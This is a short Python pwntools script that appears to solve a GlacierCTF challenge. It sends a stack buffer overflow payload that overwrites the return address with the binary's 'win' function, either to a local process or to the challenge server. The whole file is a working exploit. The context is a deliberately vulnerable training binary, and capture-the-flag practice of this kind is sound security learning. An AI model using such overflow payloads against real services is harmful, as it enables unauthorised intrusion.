from pwn import *

HOST = "challs.glacierctf.com"
PORT = 13388


def build_payload(elf: ELF) -> bytes:
    """Build the overflow payload for the challenge binary."""
    offset = 0x1c0 + 8  # 456
    payload = b"A" * offset
    payload += p64(elf.sym.win)
    return payload.ljust(666, b"C")


def main() -> None:
    context.binary = elf = ELF("./challenge", checksec=False)

    if args.REMOTE:
        io = remote(HOST, PORT)
    else:
        io = process(elf.path)

    payload = build_payload(elf)
    io.recvuntil(b"Enter your input now:\n")
    io.send(payload)
    print(io.recvall().decode(errors="ignore"))


if __name__ == "__main__":
    main()

